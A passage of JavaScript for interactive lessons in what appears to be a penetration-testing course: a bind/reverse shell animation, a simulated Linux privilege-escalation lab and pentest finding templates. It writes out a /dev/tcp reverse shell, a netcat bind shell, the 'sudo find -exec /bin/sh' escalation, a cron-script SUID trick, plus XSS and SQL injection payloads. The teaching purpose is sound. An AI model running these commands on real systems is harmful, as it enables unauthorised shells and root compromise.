        <text id="shY" x="90" y="170" text-anchor="middle" font-size="14" font-weight="800" fill="var(--teal)" opacity="0">✔ shell!</text>
      </svg><div class="w-out" id="shO">Press a button to watch the connection.</div>`;
    const P = el.querySelector('#shP'), X = el.querySelector('#shX'), Y = el.querySelector('#shY'), O = el.querySelector('#shO');
    let t = [];
    const at = (x, ms) => { P.style.transition = ms ? `transform ${ms}ms cubic-bezier(.5,0,.3,1)` : 'none'; P.style.transform = `translate(${x - 90}px,0)`; };
    el.querySelectorAll('[data-m]').forEach(b => b.onclick = () => {
      t.forEach(clearTimeout); t = []; X.setAttribute('opacity', 0); Y.setAttribute('opacity', 0);
      el.querySelectorAll('[data-m]').forEach(x => x.classList.toggle('on', x === b));
      const bind = b.dataset.m === 'bind';
      P.setAttribute('opacity', 1); P.setAttribute('fill', bind ? 'var(--coral)' : 'var(--teal)'); at(bind ? 90 : 510, 0);
      t.push(setTimeout(() => at(bind ? 252 : 162, bind ? 900 : 1500), 60));
      t.push(setTimeout(() => { if (bind) X.setAttribute('opacity', 1); else Y.setAttribute('opacity', 1); }, bind ? 1000 : 1600));
      O.textContent = bind
        ? 'BIND SHELL\nVictim (listens):   nc -lvnp 4444 -e /bin/bash\nPentester (connects): nc 10.10.10.5 4444\n\nThe victim opens a door and waits. You knock from outside, but the firewall blocks NEW inbound connections, so it fails. Works only when nothing filters inbound traffic.'
        : 'REVERSE SHELL\nPentester (listens): nc -lvnp 4444\nVictim (connects):  bash -i >& /dev/tcp/10.10.14.2/4444 0>&1\n\nThe victim calls OUT to you. Firewalls usually allow outbound traffic, so the shell arrives. This is why defenders watch for odd outbound connections (port 4444 at 3 AM: see the firewall log in SOC 2.1).';
    });
  };

  /* 8. Linux privilege escalation terminal */
  W.privesc = el => {
    const st = { root: false, cronMod: false, suidBash: false, done: {} };
    const tasks = [['id', 'Check who you are (`id`)'], ['sudo', 'Check your sudo rights (`sudo -l`)'], ['suid', 'List SUID files (`find / -perm -4000 -type f 2>/dev/null`)'], ['cron', 'Read the system crontab (`cat /etc/crontab`)'], ['root', 'Become root (use GTFOBins for find, or abuse the cron script)'], ['flag', 'Read `/root/flag.txt`']];
    el.classList.add('widget');
    el.innerHTML = `${head('Become root on web01', 'type commands')}<div class="ios-wrap"><div class="term ios"><div class="term-bar"><i></i><i></i><i></i><span>reverse shell · web01</span></div><div class="term-body" id="pvB"></div><div class="ios-in"><span id="pvP"></span><input id="pvI" autocomplete="off" autocapitalize="off" spellcheck="false" aria-label="shell command"></div></div>
      <div class="ios-tasks"><b>Your mission</b><ol id="pvT"></ol><p class="w-small">Type <code>help</code> for commands or <code>hint</code> when stuck. This is a simulation; it only understands the commands in this lesson.</p></div></div>`;
    const B = el.querySelector('#pvB'), Pr = el.querySelector('#pvP'), I = el.querySelector('#pvI'), T = el.querySelector('#pvT');
    const prompt = () => st.root ? 'root@web01:/var/www/html# ' : 'www-data@web01:/var/www/html$ ';
    const tick = k => { if (!st.done[k]) { st.done[k] = true; draw(); } };
    const draw = () => { T.innerHTML = tasks.map(([k, d]) => `<li class="${st.done[k] ? 'ok' : ''}">${st.done[k] ? '✅ ' : ''}${ic(d)}</li>`).join('') + (st.done.flag ? '<li class="ok fin">🎉 Rooted. In a report this is "Privilege escalation via sudo misconfiguration" (or "world-writable root cron script"), with the fix.</li>' : ''); };
    const out = (cmd, text) => { B.insertAdjacentHTML('beforeend', `<div class="t-line">${esc(prompt0)}${esc(cmd)}</div>${text ? `<div class="t-out">${esc(text)}</div>` : ''}`); B.scrollTop = B.scrollHeight; };
    let prompt0 = prompt(), hints = 0;
    const H = ['Start with `sudo -l`. Any program listed there runs as root.', '`find` is allowed as root. GTFOBins says: sudo find . -exec /bin/sh \\; -quit', 'Alternative path: `cat /etc/crontab`, then `ls -la /opt/scripts/backup.sh`. World-writable? Append a command with echo ... >> to it.'];
    const exec = raw => {
      prompt0 = prompt(); const c = raw.trim().replace(/\s+/g, ' ');
      if (!c) return out('', '');
      if (c === 'help') return out(c, 'Commands this lab understands: id, whoami, hostname, uname -a, pwd, ls, sudo -l, find (SUID search), getcap -r / 2>/dev/null, cat /etc/crontab, ls -la /opt/scripts/backup.sh, cat /opt/scripts/backup.sh, echo "<cmd>" >> /opt/scripts/backup.sh, sleep 60, /bin/bash -p, sudo find …, cat /etc/passwd, cat /root/flag.txt, clear, hint');
      if (c === 'hint') return out(c, H[Math.min(hints++, H.length - 1)].replace(/`/g, ''));
      if (c === 'clear') { B.innerHTML = ''; return; }
      if (c === 'id') { tick('id'); return out(c, st.root ? 'uid=0(root) gid=0(root) groups=0(root)' : 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'); }
      if (c === 'whoami') { tick('id'); return out(c, st.root ? 'root' : 'www-data'); }
      if (c === 'hostname') return out(c, 'web01');
      if (c === 'pwd') return out(c, '/var/www/html');
      if (c === 'ls' || c === 'ls -la') return out(c, 'index.php  config.php  uploads');
      if (c === 'uname -a') return out(c, 'Linux web01 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux\n(Not an ancient kernel: look for misconfigurations first.)');
      if (c === 'sudo -l') { tick('sudo'); return out(c, 'Matching Defaults entries for www-data on web01:\n    env_reset, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\n\nUser www-data may run the following commands on web01:\n    (root) NOPASSWD: /usr/bin/find'); }
      if (/^find \/ -perm (-4000|-u=s|\/4000)( -type f)?( 2>\/dev\/null)?$/.test(c)) { tick('suid'); return out(c, '/usr/bin/passwd\n/usr/bin/chsh\n/usr/bin/su\n/usr/bin/mount\n/usr/bin/umount\n/usr/bin/sudo\n/usr/bin/newgrp\n/usr/bin/gpasswd' + (st.suidBash ? '\n/usr/bin/bash   ← new! (someone ran chmod +s on it)' : '') + '\n(All standard so far. The interesting finding is in sudo -l.)'); }
      if (/^getcap -r \/( 2>\/dev\/null)?$/.test(c)) return out(c, '/usr/bin/ping cap_net_raw=ep\n(Normal. cap_setuid on python or perl would be the jackpot.)');
      if (c === 'cat /etc/crontab') { tick('cron'); return out(c, 'SHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n# m h dom mon dow user  command\n17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly\n*  *    * * *   root    /opt/scripts/backup.sh'); }
      if (c === 'ls -la /opt/scripts/backup.sh' || c === 'ls -l /opt/scripts/backup.sh') return out(c, '-rwxrwxrwx 1 root root 94 Nov 30 10:12 /opt/scripts/backup.sh\n(rwx for everyone: world-writable, and root runs it every minute!)');
      if (c === 'cat /opt/scripts/backup.sh') return out(c, '#!/bin/bash\ntar czf /var/backups/site.tgz /var/www/html' + (st.cronMod ? '\n' + st.cronMod : ''));
      const m = c.match(/^echo ['"]?(.+?)['"]? >> \/opt\/scripts\/backup\.sh$/);
      if (m) { st.cronMod = m[1]; return out(c, '(appended. Root\'s cron runs this script every minute: try sleep 60)'); }
      if (c === 'sleep 60') {
        let msg = '…one minute later, cron ran /opt/scripts/backup.sh as root.';
        if (st.cronMod && /chmod (\+s|u\+s|4755) \/(usr\/)?bin\/bash/.test(st.cronMod)) { st.suidBash = true; msg += '\n/bin/bash now has the SUID bit. Run: /bin/bash -p'; }
        else if (st.cronMod && /\/dev\/tcp\//.test(st.cronMod)) { st.root = true; tick('root'); msg += '\nA root reverse shell connected to your listener. You are root.'; }
        else if (st.cronMod) msg += '\nYour line ran as root, but it did not give you a root shell. Try: echo "chmod +s /bin/bash" >> /opt/scripts/backup.sh';
        return out(c, msg);
      }
      if (c === '/bin/bash -p' || c === 'bash -p') { if (st.suidBash) { st.root = true; tick('root'); return out(c, '(bash kept the root privileges because of -p and the SUID bit)'); } return out(c, '(still www-data: bash is not SUID)'); }
      if (/^sudo find .*-exec \/bin\/(ba)?sh( -p)? \\?; -quit$/.test(c) || /^sudo find .*-exec \/bin\/(ba)?sh/.test(c)) { st.root = true; tick('root'); return out(c, '# find ran /bin/sh as root (GTFOBins: find → sudo)'); }
      if (/^sudo find/.test(c)) return out(c, 'find ran as root, but did not start a shell. Add: -exec /bin/sh \\; -quit');
      if (/^sudo /.test(c)) return out(c, `Sorry, user www-data is not allowed to execute '${c.slice(5)}' as root on web01.`);
      if (c === 'cat /etc/passwd') return out(c, 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\npriya:x:1000:1000:Priya:/home/priya:/bin/bash');
      if (c === 'cat /root/flag.txt') { if (st.root) { tick('flag'); return out(c, 'FLAG{l00k_at_sudo_-l_f1rst}'); } return out(c, 'cat: /root/flag.txt: Permission denied'); }
      if (/^cat /.test(c)) return out(c, `cat: ${c.slice(4)}: No such file or directory (in this lab)`);
      return out(c, `${c.split(' ')[0]}: command not found in this lab. Type help.`);
    };
    const hist = []; let hp = 0;
    I.onkeydown = e => {
      if (e.key === 'Enter') { const v = I.value; if (v.trim()) { hist.push(v); hp = hist.length; } exec(v); I.value = ''; Pr.textContent = prompt(); }
      else if (e.key === 'ArrowUp' && hist.length) { hp = Math.max(0, hp - 1); I.value = hist[hp]; e.preventDefault(); }
      else if (e.key === 'ArrowDown' && hist.length) { hp = Math.min(hist.length, hp + 1); I.value = hist[hp] || ''; e.preventDefault(); }
    };
    B.innerHTML = '<div class="t-out">Connection received on 10.10.14.2 4444\nbash: no job control in this shell</div>';
    Pr.textContent = prompt(); draw();
    el.querySelector('.ios').onclick = () => I.focus({ preventScroll: true });
  };

  /* 9. Finding builder */
  W.finding = el => {
    const TPL = {
      idor: { title: 'IDOR in order API exposes other customers\' personal data', asset: 'https://shop-lab.example/api/orders/{id}', vec: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N',
        desc: 'The endpoint returns any order by its numeric ID without checking that the order belongs to the logged-in user.', impact: 'Any registered user can read every customer\'s name, address, phone number and purchases by counting through order IDs (about 48,000 orders).',
        steps: '1. Log in as test user A (priya.test).\n2. Open your order history; note the request GET /api/orders/1002.\n3. In Burp Repeater change 1002 to 1001 and send.\n4. The response contains test user B\'s order and address.', fix: 'Check object ownership on the server for every request (order.customer_id == session.user_id). Use non-guessable IDs as defence in depth. Add authorisation tests to CI.', ref: 'OWASP API1:2023 BOLA; WSTG-ATHZ-04; CWE-639' },
      xss: { title: 'Stored XSS in product reviews runs script in other users\' browsers', asset: 'https://shop-lab.example/product/42/reviews', vec: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N',
        desc: 'Review text is saved and later shown to other users without output encoding.', impact: 'An attacker can run JavaScript in the browser of anyone (including admins) who views the product page: actions on their behalf, fake login prompts, data theft from the page.',
        steps: '1. Log in as a test user.\n2. Post a review containing "><img src=x onerror=alert(document.domain)>\n3. Open the product page in another browser as a different test user.\n4. The alert shows shop-lab.example.', fix: 'Encode output for the HTML context (template auto-escaping). Add a Content-Security-Policy. Keep session cookies HttpOnly.', ref: 'OWASP A03:2021 Injection (XSS); WSTG-INPV-02; CWE-79' },
      sqli: { title: 'SQL injection in search parameter allows database access', asset: 'https://shop-lab.example/search?q=', vec: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
        desc: 'The q parameter is concatenated into an SQL query.', impact: 'An unauthenticated attacker can read and modify the database, including customer records and password hashes.',
        steps: '1. Request /search?q=shoe\' → HTTP 500 with a MySQL syntax error.\n2. Request /search?q=shoe\' AND SLEEP(5)-- - → response delayed by 5 seconds.\n3. Proof limited to database version 8.0.36 (screenshot).', fix: 'Use parameterised queries / prepared statements. Run the app with a least-privilege DB user. Turn off verbose DB errors.', ref: 'OWASP A03:2021 Injection; WSTG-INPV-05; CWE-89' },
      headers: { title: 'Missing security headers (HSTS, CSP, X-Frame-Options)', asset: 'https://shop-lab.example/', vec: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:L/I:N/A:N',
        desc: 'Responses lack Strict-Transport-Security, Content-Security-Policy and X-Frame-Options.', impact: 'Weakens defence in depth: makes SSL-stripping, clickjacking and XSS exploitation easier. Not exploitable on its own.',
        steps: '1. curl -sI https://shop-lab.example/\n2. Observe the headers above are absent.', fix: 'Add HSTS (max-age=31536000; includeSubDomains), a restrictive CSP, and X-Frame-Options: DENY (or CSP frame-ancestors).', ref: 'WSTG-CONF-07; OWASP Secure Headers Project' }
    };
    const F = [['title', 'Title', 1, 1], ['asset', 'Affected asset', 1], ['vec', 'CVSS 3.1 vector', 1], ['desc', 'Description', 3], ['impact', 'Business impact', 3], ['steps', 'Steps to reproduce', 5, 1], ['fix', 'Remediation', 3], ['ref', 'References', 3]];
    let cur = 'idor';
    el.classList.add('widget');
    el.innerHTML = `${head('Finding builder', 'edit and copy')}<div class="w-row"><span class="w-small">Start from:</span>${Object.keys(TPL).map((k, j) => `<button class="w-btn ${j ? '' : 'on'}" data-t="${k}">${{ idor: 'IDOR', xss: 'Stored XSS', sqli: 'SQL injection', headers: 'Missing headers' }[k]}</button>`).join('')}</div>
      <div class="tk fb">${F.map(([k, n, r, w]) => `<label${w ? ' class="w"' : ''}><span>${n}</span><textarea class="w-in" data-f="${k}" rows="${r}"></textarea></label>`).join('')}</div><div class="w-row"><span id="fbS"></span><button class="w-btn" id="fbC">Copy finding</button></div><pre class="w-out" id="fbO"></pre>`;
    const val = k => el.querySelector(`[data-f="${k}"]`).value.trim();
    const build = () => {
      const s = window.ATLAS.cvss31(val('vec')), sv = s === null ? 'Unscored' : sevOf(s);
      el.querySelector('#fbS').innerHTML = s === null ? '<span class="chip">Check the CVSS vector</span>' : `<span class="sev c-${SEVC[sv]}">${sv} ${s.toFixed(1)}</span>`;
      el.querySelector('#fbO').textContent = `${val('title')}\nSeverity: ${sv}${s === null ? '' : ` (CVSS 3.1 ${s.toFixed(1)}, ${val('vec')})`}\nAffected: ${val('asset')}\n\nDescription\n${val('desc')}\n\nImpact\n${val('impact')}\n\nSteps to reproduce\n${val('steps')}\n\nRemediation\n${val('fix')}\n\nReferences\n${val('ref')}`;
    };
    const load = () => { F.forEach(([k]) => el.querySelector(`[data-f="${k}"]`).value = TPL[cur][k]); build(); };
    el.querySelectorAll('[data-t]').forEach(b => b.onclick = () => { cur = b.dataset.t; el.querySelectorAll('[data-t]').forEach(x => x.classList.toggle('on', x === b)); load(); });
    el.querySelectorAll('[data-f]').forEach(x => x.oninput = build);
    el.querySelector('#fbC').onclick = e => copy(el.querySelector('#fbO').textContent, e.target);
    load();
  };
})();
